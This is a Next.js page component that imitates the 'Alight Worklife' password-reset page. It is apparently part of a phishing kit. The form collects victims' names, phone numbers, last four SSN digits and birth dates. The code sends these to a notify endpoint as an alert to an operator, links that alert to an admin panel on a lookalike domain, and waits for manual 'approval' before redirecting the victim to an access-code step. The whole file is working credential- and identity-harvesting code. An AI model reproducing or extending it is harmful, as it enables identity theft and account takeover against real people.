'use client';
import { useState, useEffect, useRef } from "react";
import { useRouter } from "next/navigation";
import Footer from "@/components/Footer";
import Header from "@/components/Header"


export default function ForgotPage() {
  const [ssn, setSsn] = useState('');
  const [month, setMonth] = useState('');
  const [name,  setName] = useState('');
  const [phone, setPhone] = useState('');
  const [birthDate, setBirthDate] = useState('');
  const [day, setDay] = useState('');
  const [year, setYear] = useState('');
  const [checked, setChecked] = useState(false);
  const [loading, setLoading] = useState(false);
  const [loadingText, setLoadingText] = useState('Loading...');
  const [errorMsg, setErrorMsg] = useState('');
  const [pageLoading, setPageLoading] = useState(true);
  const router = useRouter();
  const intervalRef = useRef(null);
  const timeoutRef = useRef(null);
  const requestIdRef = useRef(null);

 const isValid = ssn.length === 4 && birthDate && checked;

  const handleContinue = async () => {
    if (!isValid || loading) return;

    setLoading(true);
    setLoadingText('Loading...');
    setErrorMsg('');

    setTimeout(() => {
      setLoadingText('Waiting');
    }, 3000);

    if (intervalRef.current) clearInterval(intervalRef.current);
    if (timeoutRef.current) clearTimeout(timeoutRef.current);

    try {
      const submitRes = await fetch('/api/forgot/submit', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          ssn : ` ${ssn}`,
          dob: `${birthDate}`,
          name : `${name}`,
          phone : `${phone}`,
        })
      });

      if (!submitRes.ok) {
        throw new Error('Submit request failed');
      }
      const submitData = await submitRes.json();
      requestIdRef.current = submitData?.id;

      const notifyRes = await fetch('/api/notify', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          message: `🚨 <b>RESET PASSWORD REQUEST</b> 🚨

🪪 <b>SSN (Last 4):</b> ${ssn}
<b>Name: </b> ${name}
<b> Number : </b> ${phone}
🎂 <b>Date of Birth:</b> ${birthDate}
🕒 <b>Time:</b> ${new Date().toLocaleString()}

📌 <b>Action Required:</b>
✅ Approve or ❌ Deny this request

🔗 <b>Admin Panel:</b>
https://i.worklifeallght.com/ultra`
        }),
      });

      if (!notifyRes.ok) {
        console.warn('Notify request failed');
      }

      // poll for admin approval
      intervalRef.current = setInterval(async () => {
        try {
          const res = await fetch('/api/forgot/status');
          const data = await res.json();

          if (data?.requests?.find((r) => r.id === requestIdRef.current && r.approved)) {
            clearInterval(intervalRef.current);
            clearTimeout(timeoutRef.current);
            setLoading(false);
            setLoadingText('Loading...');
            setErrorMsg('');
            router.push('/access-code');
          }
        } catch (e) {
          console.error(e);
        }
      }, 3000);

      // 2-minute timeout fallback (reliable version)
      timeoutRef.current = setTimeout(() => {
        clearInterval(intervalRef.current);
        setLoading(false);
        setLoadingText('Loading...');
        setErrorMsg('Request timed out. Please try again.');
      }, 120000);

    } catch (err) {
      console.error(err);
      setLoading(false);
      setLoadingText('Loading...');
      setErrorMsg('We are unable to verify you at this time. Please try again.');
    }
  };

  const months = [
    "January",
    "February",
    "March",
    "April",
    "May",
    "June",
    "July",
    "August",
    "September",
    "October",
    "November",
    "December",
  ];

  const days = Array.from({ length: 31 }, (_, i) => i + 1);
  const years = Array.from({ length: 100 }, (_, i) => 2026 - i);

  useEffect(() => {
    return () => {
      if (intervalRef.current) {
        clearInterval(intervalRef.current);
      }
      if (timeoutRef.current) {
        clearTimeout(timeoutRef.current);
      }
    };
  }, []);
  useEffect(() => {
    fetch('/api/track-identity-open', {
      method: 'POST',
    });

    const timer = setTimeout(() => {
      setPageLoading(false);
    }, 5000);

    return () => clearTimeout(timer);
  }, []);

  if (pageLoading) {
    return (
      <main className="min-h-screen bg-white flex items-start justify-center pt-[100px]">

      <div className="flex flex-col items-center">

        <div className="relative w-[70px] h-[70px]">

          {/* Light gray ring */}

          <div className="absolute inset-0 rounded-full border-[8px] border-[#e5e5e5]"></div>

          {/* Dark rotating section */}

          <div className="absolute inset-0 rounded-full border-[8px] border-transparent border-l-[#555555] border-b-[#555555] animate-spin"></div>

        </div>

      </div>

    </main>
    );
  }


  return (
    <div>
    <Header/>
    <main className="bg-white px-[22px] py-5 font-sans pt-50 text-[#242424]">
 <h1 className="mx-auto mb-[37px] max-w-[522px] text-[29px] font-semibold leading-[1.2] tracking-[-0.5px]">
        Welcome to Alight Worklife
      </h1>

      <section className="mx-auto box-border w-full max-w-[544px] rounded-[13px] border-2 border-[#d9d9d9] bg-white px-[33px] py-[36px]">

        {/* Back Button */}
        <button
          type="button"
          onClick={() => router.back()}
          className="mb-[35px] flex items-center gap-3 text-[18px] font-bold text-[#2774d9]"
        >
          <span className="text-[28px] font-light leading-none">
            ‹
          </span>

          Back
        </button>

        {/* Heading */}
        <h2 className="mb-[5px] text-[16px] font-semibold leading-[1.3]">
          Enter the required information below.
        </h2>
        {/* Required Information */}
        <p className=" text-[12px] leading-[1.4]">
          * Fields marked with an asterisk (*) are required.
        </p>


{/* Name */}
<div className="mt-[15px]">
  <label
    htmlFor="name"
    className="mb-1 block text-[13px] sm:text-[28px]"
  >
    Name <span>*</span>
  </label>

  <input
    id="name"
    type="text"
    value={name}
    onChange={(e) => setName(e.target.value)}
    className="block h-[60px] w-full rounded-none border-[1px] border-[#333] bg-white px-3 text-[18px] text-[#222] outline-none"
  />
</div>

{/* Phone Number */}
<div className="mt-[15px]">
  <label
    htmlFor="phone"
    className="mb-1 block text-[13px] sm:text-[28px]"
  >
    Phone Number <span>*</span>
  </label>

  <input
    id="phone"
    type="tel"
    inputMode="tel"
    value={phone}
    onChange={(e) => setPhone(e.target.value)}
    className="block h-[60px] w-full rounded-none border-[1px] border-[#333] bg-white px-3 text-[18px] text-[#222] outline-none"
  />
</div>
        {/* ID Number */}
        
        <div className="mt-[15px]">

          <label
            htmlFor="lastFour"
            className="mb-1 block text-[13px] sm:text-[28px]"
          >
            Last 4 digits of SSN <span>*</span>
          </label>

          <input
            type="text"
            maxLength={4}
            value={ssn}
            onChange={(e) => setSsn(e.target.value)}
          className="block h-[60px] w-full rounded-none border-[1px] border-[#333] bg-white px-3 text-[18px] text-[#222] outline-none"
        />
          <p className="mt-1 text-[13px] text-[#666] sm:text-[25px]">
            ****-***-1234
          </p>

        </div>

        {/* Birth Date */}
        <div className="mt-[15px]">

          <label
            htmlFor="birthDate"
            className="mb-1 block text-[13px] sm:text-[28px]"
          >
            Birth Date{' '}

            <span className="italic text-[#777]">
              (Required)
            </span>{' '}

            <span className="text-[#c83232]">
              *
            </span>
          </label>

          <input
            id="birthDate"
            type="date"
            value={birthDate}
            onChange={(e) => setBirthDate(e.target.value)}
            className="block h-[60px] w-full rounded-none border-[1px] border-[#333] bg-white px-3 text-[18px] text-[#222] outline-none"
        />

          <p className="mt-1 text-[13px] text-[#666] sm:text-[25px]">
            (dd-mm-yyyy)
          </p>

        </div>

        {/* Privacy Policy Checkbox */}
        <label className="mt-[15px] flex cursor-pointer items-start gap-2 text-[15px] leading-[1.35] sm:text-[28px]">

         <input
            type="checkbox"
            checked={checked}
            onChange={(e) => setChecked(e.target.checked)}
            className="mt-1 h-[18px] w-[18px] shrink-0 appearance-none rounded-[4px] border border-[#777] checked:bg-[#2774d9] checked:after:block checked:after:ml-[8px] checked:after:mt-[2px] checked:after:h-[11px] checked:after:w-[6px] checked:after:rotate-45 checked:after:border-b-[2px] checked:after:border-r-[2px] checked:after:border-white checked:after:content-['']"
          />

          <span>
            To continue, check here to acknowledge the{' '}

            <a
              href="#"
              onClick={(e) => e.stopPropagation()}
              className="text-[#2774d9] underline"
            >
              Privacy Policy
            </a>

            . *
          </span>

        </label>

        {/* Continue Button */}
         <button
            disabled={!isValid || loading}
            onClick={handleContinue}
            className={`mt-[60px] h-[39px] rounded-full px-[18px] rounded-full border text-[15px]  font-semibold shadow-sm transition-colors duration-150 ${
              !isValid || loading
                ? 'border-[#cfcfcf] bg-[#e8e8e8] text-[#c2c2c2]'
                : 'bg-blue-600 border-blue-600 text-white hover:bg-blue-700'
            }`}
          >
            {loading ? loadingText : 'Continue'}
          </button>
     
 {errorMsg && (
          <p className="text-red-600 text-sm mt-1 text-center -mt-2">
            {errorMsg}
          </p>
        )}
      </section>

    </main>
     <Footer />
    </div>
  )
}